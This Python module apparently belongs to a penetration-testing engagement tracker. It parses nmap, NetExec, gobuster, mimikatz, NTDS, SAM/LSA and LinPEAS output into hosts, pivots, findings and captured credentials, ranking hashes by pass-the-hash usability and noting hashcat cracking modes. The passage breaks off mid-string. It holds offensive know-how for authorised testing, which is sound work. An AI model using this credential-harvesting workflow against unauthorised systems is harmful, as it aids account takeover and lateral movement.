"""Scan ingestion shared by the web UI and the CLI.

Both the browser upload and `engagement-manager import ...` call these, so
parsing and merge behaviour stays identical regardless of entry point.
"""
import ipaddress
import json
from datetime import datetime, timezone
from urllib.parse import urlsplit

from sqlalchemy import func
from sqlmodel import Session, select

from .crypto import decrypt_secret, encrypt_secret
from .models import (
    AccessLevel,
    AclFinding,
    Credential,
    CredentialSource,
    DomainUser,
    GroupMembership,
    Host,
    HostCredential,
    HostStatus,
    OPEN_PORT_STATES,
    Finding,
    Reachability,
    ReachMethod,
    ScanImport,
    SecretType,
    Service,
    Severity,
    WebPath,
)
from .parsers.gobuster import parse_gobuster
from .parsers.linpeas import LinpeasResult, SuidHint, parse_linpeas
from .parsers.winpeas import WinpeasResult, parse_winpeas
from .parsers.mimikatz import EMPTY_NT, parse_mimikatz
from .parsers.ntds import parse_ntds
from .parsers.netstat import parse_netstat
from .parsers.nmap import parse_nmap_xml
from .parsers.nxc import parse_nxc_output
from .parsers.nxc_secrets import looks_like_secrets_dump, parse_nxc_secrets
from .parsers.nxc_users import parse_nxc_users
from .parsers.roast import parse_roast
from .parsers.groups import parse_groups
from .parsers.ldap_query import parse_ldap_query, _cn_from_dn
from .parsers.bloodhound import parse_bloodhound_zip

# Order access levels so a stronger result replaces a weaker one on re-import.
_LEVEL_RANK = {
    AccessLevel.none: 0,
    AccessLevel.user: 1,
    AccessLevel.admin: 2,
    AccessLevel.domain_admin: 3,
}


def decode_text(data: bytes) -> str:
    """Decode an uploaded tool output, whatever wrote it.

    PowerShell's `>` and Out-File (Windows PowerShell 5.1) write UTF-16LE with a
    BOM, so `netstat -ano > out.txt` on a target arrives as UTF-16; most other
    tools write UTF-8. Detect the BOM, or the telltale NUL bytes of BOM-less
    UTF-16, before falling back to UTF-8.
    """
    if data.startswith((b"\xff\xfe", b"\xfe\xff")):
        return data.decode("utf-16", errors="replace")
    if data.startswith(b"\xef\xbb\xbf"):
        return data[3:].decode("utf-8", errors="replace")
    sample = data[:4000]
    if sample and sample.count(b"\0") > len(sample) // 4:
        # ASCII text in UTF-16 has a NUL in every other byte; its position says which order.
        le = sample[1::2].count(0) > sample[0::2].count(0)
        return data.decode("utf-16-le" if le else "utf-16-be", errors="replace")
    return data.decode("utf-8", errors="replace")


def _get_or_create_host(session: Session, engagement_id: int, ip: str) -> tuple[Host, bool]:
    host = session.exec(
        select(Host).where(Host.engagement_id == engagement_id, Host.ip == ip)
    ).first()
    if host:
        return host, False
    host = Host(engagement_id=engagement_id, ip=ip)
    session.add(host)
    session.flush()
    return host, True


def _fill_blank(host: Host, attr: str, value: str | None) -> None:
    """Set a host identity field from a scan only when the operator left it empty.

    Re-imports must not overwrite hostname, OS, or domain the operator already
    corrected. Later scans still fill blanks, the same way service product and
    version are filled in import_nmap().
    """
    if value and not getattr(host, attr):
        setattr(host, attr, value)


def _record_reach(
    session: Session,
    engagement_id: int,
    host_id: int,
    vantage_host_id: int | None,
    scan_id: int | None,
) -> None:
    """Ensure a reach edge from the scan's vantage to this host exists.

    A host scanned from the operator box (vantage None) is reachable directly; a
    host scanned from a pivot is reachable through it. We don't self-link a pivot
    to itself, and we don't duplicate an edge that's already recorded.
    """
    if host_id == vantage_host_id:
        return
    existing = session.exec(
        select(Reachability).where(
            Reachability.engagement_id == engagement_id,
            Reachability.host_id == host_id,
            Reachability.via_host_id == vantage_host_id,
        )
    ).first()
    if existing:
        return
    session.add(
        Reachability(
            engagement_id=engagement_id,
            host_id=host_id,
            via_host_id=vantage_host_id,
            method=ReachMethod.direct if vantage_host_id is None else ReachMethod.other,
            discovered_by_scan_id=scan_id,
        )
    )


def _guess_secret_type(secret: str) -> SecretType:
    if ":" in secret and all(len(p) == 32 for p in secret.split(":")[:2]):
        return SecretType.ntlm
    if len(secret) == 32 and all(c in "0123456789abcdefABCDEF" for c in secret):
        return SecretType.nt_hash
    return SecretType.password


# When mimikatz results for one account merge across uploads, the primary stored
# secret should be the most directly usable one no matter what order the files
# arrived in: a pass-the-hash NT hash or a plaintext beats a crack-only DCC2
# cached hash. A secret that loses the primary slot is kept (as the cracked
# plaintext behind a hash, or in the notes) so nothing an upload brought is lost.
_SECRET_USABILITY = {
    SecretType.nt_hash: 3,
    SecretType.ntlm: 3,
    SecretType.lm_hash: 3,
    SecretType.password: 2,
    SecretType.dcc2: 1,
}


def _secret_label(secret_type: SecretType, value: str) -> str:
    """Human-readable 'what' for a mimikatz secret recorded in a credential note."""
    if secret_type in (SecretType.nt_hash, SecretType.ntlm, SecretType.lm_hash):
        return f"NT hash {value}"
    if secret_type == SecretType.dcc2:
        return f"DCC2 (hashcat -m 2100) {value}"
    return f"password {value}"


def import_nmap(
    session: Session,
    engagement_id: int,
    raw: str,
    filename: str | None = None,
    vantage_host_id: int | None = None,
) -> ScanImport:
    parsed_hosts = parse_nmap_xml(raw)
    created = updated = skipped = 0
    touched: list[int] = []
    for ph in parsed_hosts:
        host, is_new = _get_or_create_host(session, engagement_id, ph.ip)
        created += is_new
        updated += not is_new
        touched.append(host.id)
        _fill_blank(host, "hostname", ph.hostname)
        _fill_blank(host, "os", ph.os)
        if ph.status in HostStatus.__members__:
            host.status = HostStatus(ph.status)
        host.last_seen = datetime.now(timezone.utc)

        existing = {(s.port, s.protocol): s for s in host.services}
        for svc in ph.services:
            is_open = svc.state in OPEN_PORT_STATES
            known = existing.get((svc.port, svc.protocol))
            if known is not None:
                if not is_open:
                    continue  # a closed/filtered result says nothing new about a stored port
                if known.state not in OPEN_PORT_STATES:
                    known.state = svc.state  # this scan reached it, e.g. direct after a proxied one
                # Fill blanks from a later or deeper scan; never overwrite
                # values the user edited or an earlier scan already found.
                for attr in ("service_name", "product", "version", "banner"):
                    if not getattr(known, attr) and getattr(svc, attr):
                        setattr(known, attr, getattr(svc, attr))
                continue
            if not is_open:
                # Closed / filtered aren't open ports. Through proxychains nmap
                # reports nearly every port this way, so storing them buries the real ones.
                skipped += 1
                continue
            session.add(
                Service(
                    host_id=host.id,
                    port=svc.port,
                    protocol=svc.protocol,
                    state=svc.state,
                    service_name=svc.service_name,
                    product=svc.product,
                    version=svc.version,
                    banner=svc.banner,
                )
            )

    summary = f"Parsed {len(parsed_hosts)} host(s): {created} new, {updated} updated."
    if skipped:
        summary += f" {skipped} closed/filtered port result(s) not stored."
    record = ScanImport(
        engagement_id=engagement_id,
        tool="nmap",
        vantage_host_id=vantage_host_id,
        filename=filename,
        raw=raw,
        summary=summary,
        hosts_created=created,
        hosts_updated=updated,
    )
    session.add(record)
    session.flush()
    for host_id in touched:
        _record_reach(session, engagement_id, host_id, vantage_host_id, record.id)
    session.commit()
    session.refresh(record)
    return record


def import_nxc(
    session: Session,
    engagement_id: int,
    raw: str,
    filename: str | None = None,
    vantage_host_id: int | None = None,
) -> ScanImport:
    # A --sam / --lsa dump pasted here would import nothing useful (the plain
    # parser reads only login lines, not the pwdump hashes), so steer it to the
    # right place instead of silently dropping the hashes.
    if looks_like_secrets_dump(raw):
        raise ValueError(
            "this looks like a NetExec --sam / --lsa secrets dump; import it under "
            "the 'NetExec SAM/LSA' tab (CLI: import nxc_secrets) so the hashes are captured"
        )
    parsed = parse_nxc_output(raw)
    created = updated = 0
    touched: list[int] = []
    for ip, ph in parsed.hosts.items():
        host, is_new = _get_or_create_host(session, engagement_id, ip)
        created += is_new
        updated += not is_new
        touched.append(host.id)
        _fill_blank(host, "hostname", ph.hostname)
        _fill_blank(host, "domain", ph.domain)
        _fill_blank(host, "os", ph.os)
        host.status = HostStatus.alive
        host.last_seen = datetime.now(timezone.utc)

    creds_added = 0
    for auth in parsed.auths:
        host = session.exec(
            select(Host).where(Host.engagement_id == engagement_id, Host.ip == auth.ip)
        ).first()
        # Match on username + domain. A local account (no domain) and a domain
        # account can share a username and even a secret yet be different
        # principals, so they stay distinct here; merge them by hand on the
        # Credentials page if they turn out to be the same.
        cred = session.exec(
            select(Credential).where(
                Credential.engagement_id == engagement_id,
                Credential.username == auth.username,
                Credential.domain == auth.domain,
            )
        ).first()
        if not cred:
            cred = Credential(
                engagement_id=engagement_id,
                domain=auth.domain,
                username=auth.username,
                secret_encrypted=encrypt_secret(auth.secret),
                secret_type=_guess_secret_type(auth.secret),
                source=CredentialSource.nxc,
                validated=auth.success,  # a failed guess is not validated
            )
            session.add(cred)
            session.flush()
            creds_added += 1
        elif auth.success and not cred.validated:
            cred.validated = True
            session.add(cred)
        if host:
            if auth.success:
                level = AccessLevel.admin if auth.admin else AccessLevel.user
            else:
                level = AccessLevel.none
            # One result per host+protocol: keep the best (a later success beats
            # an earlier failure; admin beats user) instead of duplicating rows.
            existing = session.exec(
                select(HostCredential).where(
                    HostCredential.host_id == host.id,
                    HostCredential.credential_id == cred.id,
                    HostCredential.proto == auth.proto,
                )
            ).first()
            if existing is None:
                session.add(
                    HostCredential(
                        host_id=host.id,
                        credential_id=cred.id,
                        access_level=level,
                        proven=auth.success,
                        proto=auth.proto,
                    )
                )
            elif auth.success and (
                not existing.proven
                or _LEVEL_RANK[level] > _LEVEL_RANK.get(existing.access_level, 0)
            ):
                existing.proven = True
                existing.access_level = level
                session.add(existing)

    summary = (
        f"Parsed {len(parsed.hosts)} host(s): {created} new, {updated} updated; "
        f"{creds_added} new credential(s), {len(parsed.auths)} auth result(s)."
    )
    record = ScanImport(
        engagement_id=engagement_id,
        tool="nxc",
        vantage_host_id=vantage_host_id,
        filename=filename,
        raw=raw,
        summary=summary,
        hosts_created=created,
        hosts_updated=updated,
    )
    session.add(record)
    session.flush()
    for host_id in touched:
        _record_reach(session, engagement_id, host_id, vantage_host_id, record.id)
    session.commit()
    session.refresh(record)
    return record


def import_gobuster(
    session: Session,
    engagement_id: int,
    raw: str,
    filename: str | None = None,
    vantage_host_id: int | None = None,
    url: str | None = None,
) -> ScanImport:
    """Store web paths found by `gobuster dir` on the target host.

    The target comes from the `[+] Url:` banner in the output; an `-o` results
    file has no banner, so `url` lets the caller supply (or override) it. The
    host is matched by IP or hostname from the URL — created if new — and the
    web port itself is recorded as an open service. Paths de-duplicate on
    (host, base URL, path); a re-import refreshes status, size, and redirect.
    """
    parsed = parse_gobuster(raw)
    base = (url or "").strip().rstrip("/") or parsed.url
    if not base:
        raise ValueError(
            "no '[+] Url:' banner in the output (a gobuster -o file omits it); "
            "enter the target URL"
        )
    if "://" not in base:
        base = "http://" + base
    if not parsed.entries:
        raise ValueError("no gobuster result lines found")

    parts = urlsplit(base)
    name = parts.hostname or ""
    if not name:
        raise ValueError(f"can't tell the target host from URL {base!r}")
    scheme = (parts.scheme or "http").lower()
    port = parts.port or (443 if scheme == "https" else 80)

    # Match the URL's name against a known host by IP or hostname; create by IP
    # (or by name, for a vhost we only know by name) if it's new.
    host = session.exec(
        select(Host).where(
            Host.engagement_id == engagement_id,
            (Host.ip == name) | (func.lower(Host.hostname) == name.lower()),
        )
    ).first()
    created = 0
    if host is None:
        host, is_new = _get_or_create_host(session, engagement_id, name)
        created += is_new
    host.status = HostStatus.alive
    host.last_seen = datetime.now(timezone.utc)
    session.add(host)

    # Something answered on this port, so record the service if nmap hasn't.
    svc = next((s for s in host.services if s.port == port and s.protocol == "tcp"), None)
    if svc is None:
        session.add(Service(host_id=host.id, port=port, protocol="tcp", state="open", service_name=scheme))
    elif not svc.service_name:
        svc.service_name = scheme
        session.add(svc)

    existing = {
        (w.base_url.lower(), w.path): w
        for w in session.exec(
            select(WebPath).where(WebPath.host_id == host.id)
        ).all()
    }
    added = updated = known = 0
    for e in parsed.entries:
        cur = existing.get((base.lower(), e.path))
        if cur is None:
            session.add(
                WebPath(
                    host_id=host.id,
                    base_url=base,
                    port=port,
                    path=e.path,
                    status=e.status,
                    size=e.size,
                    redirect=e.redirect,
                )
            )
            added += 1
        elif (cur.status, cur.size, cur.redirect) != (e.status, e.size, e.redirect):
            cur.status, cur.size, cur.redirect = e.status, e.size, e.redirect
            session.add(cur)
            updated += 1
        else:
            known += 1

    summary = f"Parsed {len(parsed.entries)} path(s) on {base}: {added} new"
    if updated:
        summary += f", {updated} updated"
    if known:
        summary += f", {known} already known"
    summary += "."
    record = ScanImport(
        engagement_id=engagement_id,
        tool="gobuster",
        vantage_host_id=vantage_host_id,
        filename=filename,
        raw=raw,
        summary=summary,
        hosts_created=created,
        hosts_updated=0 if created else 1,
    )
    session.add(record)
    session.flush()
    _record_reach(session, engagement_id, host.id, vantage_host_id, record.id)
    session.commit()
    session.refresh(record)
    return record


def import_mimikatz(
    session: Session,
    engagement_id: int,
    raw: str,
    filename: str | None = None,
    source_host_id: int | None = None,
) -> ScanImport:
    """Store hashes and passwords from mimikatz output as credentials.

    `source_host_id` is the box the dump was taken on. It is recorded on the
    import and named in each credential's notes; it is not a pivot, so no
    reach edge is added. Accounts merge on username + domain (case-insensitive):
    a known account gains a missing cracked password, and a different hash is
    noted rather than overwriting what is already stored.
    """
    dump = parse_mimikatz(raw)
    host = session.get(Host, source_host_id) if source_host_id else None
    if host is not None and host.engagement_id != engagement_id:
        host = None
    if host is not None:
        # The dump names the box and its AD domain; fill them in if unknown.
        if dump.computer and not host.hostname:
            host.hostname = dump.computer
        if dump.domain_fqdn and not host.domain:
            host.domain = dump.domain_fqdn
        session.add(host)
    where = f" on {host.hostname or host.ip}" if host else (f" on {dump.computer}" if dump.computer else "")

    added = updated = known = 0
    for pc in dump.creds:
        # An NT hash or a plaintext is directly usable, so it's the primary
        # secret; a cached-only logon (DCC2) has just the crackable hash.
        secret = pc.nt_hash or pc.password or pc.dcc2
        if not secret:
            continue
        cracked = pc.password if pc.nt_hash else None
        if pc.nt_hash:
            secret_type = SecretType.nt_hash
        elif secret == pc.dcc2:
            secret_type = SecretType.dcc2
        else:
            secret_type = SecretType.password
        notes = [f"mimikatz {pc.source}{where}"]
        if pc.machine_account:
            notes.append("machine account")
        if pc.password and pc.password_is_hex:
            notes.append("Kerberos cleartext password shown as hex (raw password bytes)")
        if pc.nt_hash == EMPTY_NT:
            notes.append("NT hash of an empty password")
        if pc.previous_nt:
            notes.append("previous NT hashes: " + ", ".join(pc.previous_nt))
        if secret_type == SecretType.dcc2:
            notes.append("cached domain logon; crack offline with hashcat -m 2100")
        elif pc.dcc2:
            # The account also has a DCC2 hash; keep it alongside the better secret.
            notes.append(f"DCC2 (hashcat -m 2100): {pc.dcc2}")

        stmt = select(Credential).where(
            Credential.engagement_id == engagement_id,
            func.lower(Credential.username) == pc.username.lower(),
        )
        stmt = stmt.where(
            func.lower(Credential.domain) == pc.domain.lower() if pc.domain else Credential.domain.is_(None)
        )
        cred = next((c for c in session.exec(stmt).all() if not c.ticket_filename), None)

        if cred is None:
            session.add(Credential(
                engagement_id=engagement_id,
                domain=pc.domain,
                username=pc.username,
                secret_encrypted=encrypt_secret(secret),
                cracked_encrypted=encrypt_secret(cracked) if cracked else None,
                secret_type=secret_type,
                source=CredentialSource.dump,
                notes="; ".join(notes),
            ))
            added += 1
            continue

        try:
            stored = decrypt_secret(cred.secret_encrypted)
        except ValueError:
            stored = None
        changed = False

        known_secrets = {s.lower() for s in (pc.nt_hash, pc.password, pc.dcc2) if s}
        already_primary = stored is not None and stored.lower() in known_secrets

        if cracked and not cred.cracked_encrypted and stored and stored.lower() == (pc.nt_hash or "").lower():
            # We already store this NT hash as the primary; fold in its plaintext.
            cred.cracked_encrypted = encrypt_secret(cracked)
            changed = True

        if already_primary:
            pass  # this dump's secret is the one already stored; nothing to upgrade
        elif stored is not None and _SECRET_USABILITY.get(secret_type, 0) > _SECRET_USABILITY.get(cred.secret_type, 0):
            # A more usable secret arrived than the one stored as the primary —
            # e.g. a pass-the-hash NT hash for an account we had only a crack-only
            # DCC2 for, when dcc2.txt was uploaded before lsass.txt. Promote it,
            # and keep the demoted secret: a plaintext behind this hash becomes
            # the cracked value, anything else is preserved in the notes.
            if secret_type == SecretType.nt_hash and cred.secret_type == SecretType.password:
                if not cred.cracked_encrypted:
                    cred.cracked_encrypted = cred.secret_encrypted  # the stored plaintext
            else:
                demoted = f"mimikatz{where}: {_secret_label(cred.secret_type, stored)}"
                if demoted not in (cred.notes or ""):
                    cred.notes = f"{cred.notes}; {demoted}" if cred.notes else demoted
            cred.secret_encrypted = encrypt_secret(secret)
            cred.secret_type = secret_type
            if cracked and not cred.cracked_encrypted:
                cred.cracked_encrypted = encrypt_secret(cracked)
            changed = True
        else:
            # Same account, a different or less usable secret (a changed hash, or
            # a cached DCC2 alongside a hash we keep as the primary): record it in
            # the notes so nothing is lost, without overwriting the primary.
            extra = f"mimikatz{where}: {_secret_label(secret_type, secret)}"
            if extra not in (cred.notes or ""):
                cred.notes = f"{cred.notes}; {extra}" if cred.notes else extra
                changed = True

        if changed:
            session.add(cred)
            updated += 1
        else:
            known += 1

    cmds = ", ".join(c for c in dict.fromkeys(dump.commands) if c != "exit") or "mimikatz"
    summary = (
        f"Parsed {len(dump.creds)} account(s) from {cmds}{where}: "
        f"{added} new credential(s), {updated} updated, {known} already known."
    )
    record = ScanImport(
        engagement_id=engagement_id,
        tool="mimikatz",
        vantage_host_id=host.id if host else None,
        filename=filename,
        raw=raw,
        summary=summary,
        hosts_created=0,
        hosts_updated=1 if host else 0,
    )
    session.add(record)
    session.commit()
    session.refresh(record)
    return record


def import_ntds(
    session: Session,
    engagement_id: int,
    raw: str,
    filename: str | None = None,
    source_host_id: int | None = None,
    default_domain: str | None = None,
) -> ScanImport:
    """Store the NT hashes from an NTDS dump as credentials.

    This is a full domain hash dump (impacket secretsdump / NetExec ``--ntds``):
    one ``user:rid:lm:nt:::`` line per account. Each NT hash becomes a pass-the-
    hash credential (``secret_type`` ``nt_hash``), merged on username + domain
    (case-insensitive) the same way mimikatz dumps are, so re-importing the same
    file is idempotent and an account already captured another way keeps its
    primary secret while the RID, account status, any LM hash, and a differing NT
    hash are recorded in the notes rather than dropped.

    `source_host_id` is the DC the dump was taken on. It is recorded on the
    import and named in each credential's notes; it is not a pivot, so no reach
    edge is added.

    The lines of an NTDS.dit dump are bare ``sAMAccountName``s with no domain,
    yet the dump *is* the domain's account database, so every account belongs to
    the DC's AD domain. That domain is stamped onto each account — taken from
    `default_domain` when given, else from the DC's (`source_host_id`) stored
    domain — so the credentials carry the right domain and merge with accounts
    captured under it elsewhere. A line that already carries an explicit
    ``DOMAIN\\`` prefix keeps its own.
    """
    entries = parse_ntds(raw)
    host = session.get(Host, source_host_id) if source_host_id else None
    if host is not None and host.engagement_id != engagement_id:
        host = None
    where = f" on {host.hostname or host.ip}" if host else ""
    domain = (default_domain or "").strip() or (host.domain if host else None)
    if domain:
        for e in entries:
            if not e.domain:
                e.domain = domain

    added = updated = known = 0
    disabled = machines = empty_pw = 0
    for e in entries:
        if e.machine_account:
            machines += 1
        if e.enabled is False:
            disabled += 1
        if e.nt_hash == EMPTY_NT:
            empty_pw += 1

        notes = [f"NTDS dump{where}"]
        if e.rid is not None:
            notes.append(f"RID {e.rid}")
        if e.machine_account:
            notes.append("machine account")
        if e.enabled is False:
            notes.append("account disabled")
        if e.lm_hash:
            notes.append(f"LM hash {e.lm_hash}")
        if e.nt_hash == EMPTY_NT:
            notes.append("NT hash of an empty password")

        stmt = select(Credential).where(
            Credential.engagement_id == engagement_id,
            func.lower(Credential.username) == e.username.lower(),
        )
        stmt = stmt.where(
            func.lower(Credential.domain) == e.domain.lower() if e.domain
            else Credential.domain.is_(None)
        )
        # A Kerberos ticket shares the account name but is a different kind of
        # secret, so never merge the hash onto it.
        cred = next((c for c in session.exec(stmt).all() if not c.ticket_filename), None)

        if cred is None:
            session.add(Credential(
                engagement_id=engagement_id,
                domain=e.domain,
                username=e.username,
                secret_encrypted=encrypt_secret(e.nt_hash),
                secret_type=SecretType.nt_hash,
                source=CredentialSource.dump,
                notes="; ".join(notes),
            ))
            added += 1
            continue

        try:
            stored = decrypt_secret(cred.secret_encrypted)
        except ValueError:
            stored = None

        if stored is not None and stored.lower() == e.nt_hash:
            known += 1  # already stored as the primary secret
            continue

        if stored is not None and _SECRET_USABILITY[SecretType.nt_hash] > _SECRET_USABILITY.get(
            cred.secret_type, 0
        ):
            # The stored primary is a less usable secret (a crack-only DCC2, or a
            # plaintext) — promote the NT hash and keep the old one: a plaintext
            # becomes the cracked value behind the hash, anything else to notes.
            if cred.secret_type == SecretType.password and not cred.cracked_encrypted:
                cred.cracked_encrypted = cred.secret_encrypted
            elif stored:
                demoted = f"NTDS{where}: {_secret_label(cred.secret_type, stored)}"
                if demoted not in (cred.notes or ""):
                    cred.notes = f"{cred.notes}; {demoted}" if cred.notes else demoted
            cred.secret_encrypted = encrypt_secret(e.nt_hash)
            cred.secret_type = SecretType.nt_hash
            session.add(cred)
            updated += 1
        else:
            # An equally usable hash is already the primary but it differs (a
            # password change between dumps, or a hash from another source):
            # record this one in the notes without overwriting what is stored.
            extra = f"NTDS{where}: {_secret_label(SecretType.nt_hash, e.nt_hash)}"
            if extra not in (cred.notes or ""):
                cred.notes = f"{cred.notes}; {extra}" if cred.notes else extra
                session.add(cred)
                updated += 1
            else:
                known += 1

    bits = [f"{len(entries)} account(s)"]
    if machines:
        bits.append(f"{machines} machine account(s)")
    if disabled:
        bits.append(f"{disabled} disabled")
    if empty_pw:
        bits.append(f"{empty_pw} with a blank password")
    scope = f" ({domain})" if domain else ""
    summary = (
        f"NTDS dump{where}{scope}: " + ", ".join(bits) + "; "
        f"{added} new credential(s), {updated} updated, {known} already known."
    )
    record = ScanImport(
        engagement_id=engagement_id,
        tool="ntds",
        vantage_host_id=host.id if host else None,
        filename=filename,
        raw=raw,
        summary=summary,
        hosts_created=0,
        hosts_updated=1 if host else 0,
    )
    session.add(record)
    session.commit()
    session.refresh(record)
    return record


def import_nxc_secrets(
    session: Session,
    engagement_id: int,
    raw: str,
    filename: str | None = None,
    source_host_id: int | None = None,
) -> ScanImport:
    """Store the secrets from a NetExec ``--sam`` / ``--lsa`` dump as credentials.

    One importer handles both (and a file holding both): SAM gives local-account
    NT hashes, LSA adds the computer account's NT hash, cached-logon DCC2 hashes,
    and any cleartext service / default-password secrets. Kerberos keys and raw
    key material in the LSA output are skipped — they are not reusable account
    credentials.

    SAM accounts and other bare-named local secrets are stamped with the host's
    NetBIOS name as their domain (so you can see which box each came from, and a
    local ``Administrator`` stays distinct from the domain one and from the local
    admins of other boxes). Entries that carry an explicit domain — the
    ``DOMAIN\\HOST$`` machine account and the ``DOMAIN/user`` cached logons — keep
    their own.

    The box the dump came from is taken from `source_host_id` when given, else
    matched (or created) from the IP in the output. Its hostname / domain / OS
    are filled in from the banner, and it is recorded on the import and named in
    each credential's notes; it is not a pivot, so no reach edge is added.

    Accounts merge on username + domain (case-insensitively) exactly as the NTDS
    and mimikatz dumps do: a re-import is idempotent, a more usable secret is
    promoted over a weaker one already stored (e.g. an NT hash over a crack-only
    DCC2, keeping a demoted plaintext as the cracked value), and a differing
    secret is recorded in the notes rather than overwriting the primary. The
    ordinary login lines NetExec prints are left to the NetExec importer.
    """
    dump = parse_nxc_secrets(raw)
    if not dump.secrets:
        # Nothing to store: either a plain NetExec scan dropped in the wrong tab,
        # or a dump whose accounts all errored out. Say which, so the fix is clear.
        if looks_like_secrets_dump(raw):
            raise ValueError(
                "this is a NetExec SAM/LSA dump but no credentials could be read from it "
                "(the accounts may have errored during extraction)"
            )
        raise ValueError(
            "no SAM/LSA hash lines found — if this is a plain NetExec scan, import it "
            "under the 'NetExec' tab (CLI: import nxc) instead"
        )

    host = session.get(Host, source_host_id) if source_host_id else None
    if host is not None and host.engagement_id != engagement_id:
        host = None
    created = 0
    if host is None and dump.ip:
        host, is_new = _get_or_create_host(session, engagement_id, dump.ip)
        created += is_new
    if host is not None:
        _fill_blank(host, "hostname", dump.hostname)
        _fill_blank(host, "domain", dump.ad_domain)
        _fill_blank(host, "os", dump.os)
        host.status = HostStatus.alive
        host.last_seen = datetime.now(timezone.utc)
        session.add(host)
        session.flush()
    where = f" on {host.hostname or host.ip}" if host else ""

    # Bare-named local accounts belong to this machine; stamp its NetBIOS name as
    # their domain. This records which box each came from and keeps a local
    # Administrator distinct from the domain one and from other boxes' local
    # admins. Entries that already carry a domain (the machine account, cached
    # logons) keep their own.
    machine = dump.hostname or (host.hostname if host else None)
    if machine:
        for s in dump.secrets:
            if not s.domain:
                s.domain = machine

    added = updated = known = 0
    nt = dcc2 = plaintext = 0
    for s in dump.secrets:
        if s.nt_hash:
            value, secret_type = s.nt_hash, SecretType.nt_hash
            nt += 1
        elif s.password:
            value, secret_type = s.password, SecretType.password
            plaintext += 1
        elif s.dcc2:
            value, secret_type = s.dcc2, SecretType.dcc2
            dcc2 += 1
        else:
            continue

        notes = [f"nxc {s.kind}{where}"]
        if s.rid is not None:
            notes.append(f"RID {s.rid}")
        if s.machine_account:
            notes.append("machine account")
        if s.lm_hash:
            notes.append(f"LM hash {s.lm_hash}")
        if secret_type == SecretType.nt_hash and value == EMPTY_NT:
            notes.append("NT hash of an empty password")
        if secret_type == SecretType.dcc2:
            notes.append("cached domain logon; crack offline with hashcat -m 2100")

        stmt = select(Credential).where(
            Credential.engagement_id == engagement_id,
            func.lower(Credential.username) == s.username.lower(),
        )
        stmt = stmt.where(
            func.lower(Credential.domain) == s.domain.lower() if s.domain
            else Credential.domain.is_(None)
        )
        # A Kerberos ticket shares the account name but is a different kind of
        # secret, so never merge onto it.
        cred = next((c for c in session.exec(stmt).all() if not c.ticket_filename), None)

        if cred is None:
            session.add(Credential(
                engagement_id=engagement_id,
                domain=s.domain,
                username=s.username,
                secret_encrypted=encrypt_secret(value),
                secret_type=secret_type,
                source=CredentialSource.dump,
                notes="; ".join(notes),
            ))
            added += 1
            continue

        try:
            stored = decrypt_secret(cred.secret_encrypted)
        except ValueError:
            stored = None

        if stored is not None and stored.lower() == value.lower():
            known += 1  # already stored as the primary secret
            continue

        if stored is not None and _SECRET_USABILITY.get(secret_type, 0) > _SECRET_USABILITY.get(
            cred.secret_type, 0
        ):
            # A more usable secret than the stored primary: promote it, keeping
            # the old one (a plaintext becomes the cracked value behind the hash,
            # anything else goes to the notes).
            if secret_type == SecretType.nt_hash and cred.secret_type == SecretType.password:
                if not cred.cracked_encrypted:
                    cred.cracked_encrypted = cred.secret_encrypted
            elif stored:
                demoted = f"nxc {dump.kind}{where}: {_secret_label(cred.secret_type, stored)}"
                if demoted not in (cred.notes or ""):
                    cred.notes = f"{cred.notes}; {demoted}" if cred.notes else demoted
            cred.secret_encrypted = encrypt_secret(value)
            cred.secret_type = secret_type
            session.add(cred)
            updated += 1
        else:
            # Same account, a different or less usable secret: record it in the
            # notes without overwriting the primary.
            extra = f"nxc {s.kind}{where}: {_secret_label(secret_type, value)}"
            if extra not in (cred.notes or ""):
                cred.notes = f"{cred.notes}; {extra}" if cred.notes else extra
                session.add(cred)
                updated += 1
            else:
                known += 1

    bits = [f"{len(dump.secrets)} secret(s)"]
    if nt:
        bits.append(f"{nt} NT hash(es)")
    if dcc2:
        bits.append(f"{dcc2} cached DCC2")
    if plaintext:
        bits.append(f"{plaintext} cleartext")
    summary = (
        f"nxc {dump.kind} dump{where}: " + ", ".join(bits) + "; "
        f"{added} new credential(s), {updated} updated, {known} already known."
    )
    record = ScanImport(
        engagement_id=engagement_id,
        tool="nxc_secrets",
        vantage_host_id=host.id if host else None,
        filename=filename,
        raw=raw,
        summary=summary,
        hosts_created=created,
        hosts_updated=1 if (host and not created) else 0,
    )
    session.add(record)
    session.commit()
    session.refresh(record)
    return record


def _upsert_finding(
    session: Session,
    engagement_id: int,
    host_id: int,
    title: str,
    severity: Severity,
    description: str,
    steps: str | None = None,
) -> bool:
    """Create a finding, or refresh one with the same title on this host.

    LinPEAS findings carry a fixed title each, so re-importing a fresh scan
    updates the detail in place instead of piling up duplicates. A finding the
    operator has since edited keeps its body only if the title still matches;
    that is the trade for idempotent re-import. Returns True when a new one was
    added.
    """
    existing = session.exec(
        select(Finding).where(
            Finding.engagement_id == engagement_id,
            Finding.host_id == host_id,
            Finding.title == title,
        )
    ).first()
    if existing is not None:
        existing.severity = severity
        existing.description = description
        existing.steps = steps
        session.add(existing)
        return False
    session.add(
        Finding(
            engagement_id=engagement_id,
            host_id=host_id,
            title=title,
            severity=severity,
            description=description,
            steps=steps or None,
        )
    )
    return True


def _linpeas_findings(
    session: Session, engagement_id: int, host_id: int, parsed: LinpeasResult
) -> int:
    """Turn the parsed privesc leads into per-host findings, narrowed to the
    detected OS. Returns the number of new findings added."""
    added = 0
    distro = parsed.distro_name
    dver = parsed.distro_version
    kernel = parsed.kernel_version
    kbuild = parsed.kernel_build
    os_label = parsed.os_summary or "this host"

    if parsed.kernel_exploits:
        # Classify each entry against the detected OS. 'fits' stays in the main
        # list; 'patched' (host runs a newer build of the same kernel line than
        # the one LES was written against) and 'mismatch' (tagged for another
        # distro/version) are demoted with their reason, not dropped — the tags
        # are illustrative and distro-independent LPEs are only loosely tagged.
        verdicts = [(k, k.verdict(distro, dver, kbuild)) for k in parsed.kernel_exploits]
        likely = [k for k, v in verdicts if v == "fits"]
        patched = [k for k, v in verdicts if v == "patched"]
        mism = [k for k, v in verdicts if v == "mismatch"]
        body = [
            f"linux-exploit-suggester candidates for kernel {parsed.kernel or '?'} "
            f"on {parsed.distro or 'Linux'}:"
        ]
        for k in likely:
            exposure = f" — exposure: {k.exposure}" if k.exposure else ""
            tags = f" [{k.tags}]" if k.tags else ""
            body.append(f"- {k.cve}: {k.title}{exposure}{tags}")
        if not likely:
            body.append("- none fit this kernel/distro once narrowed (see lower priority below)")
        if patched:
            body.append(
                "\nLikely already patched — linux-exploit-suggester tagged these against an "
                f"older build of this kernel line than the host's ({parsed.kernel}); Ubuntu/Debian "
                "backport fixes within the same version, bumping only the -NN: "
